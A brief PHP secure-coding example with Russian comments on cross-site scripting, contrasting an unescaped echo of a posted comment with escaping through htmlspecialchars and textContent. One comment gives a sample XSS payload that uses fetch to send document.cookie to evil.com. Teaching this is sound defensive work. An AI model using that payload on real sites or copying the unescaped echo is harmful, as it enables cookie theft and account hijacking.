<?php
// Контекст: вывод данных в HTML
// ❌ Никогда так не делать
echo "<p>Ваш комментарий: " . $_POST['comment'] . "</p>";
// При comment = <script>fetch('https://evil.com/?c='+document.cookie)</script>
// - кража куки всех пользователей, видящих страницу
 
// ✅ Экранирование по контексту
echo "<p>Ваш комментарий: " . htmlspecialchars($_POST['comment'], ENT_QUOTES, 'UTF-8') . "</p>";
 
// ✅ В JavaScript - аналогично избегать innerHTML
// document.getElementById('comment').textContent = userInput; // безопасно
// document.getElementById('comment').innerHTML = userInput;   // опасно!
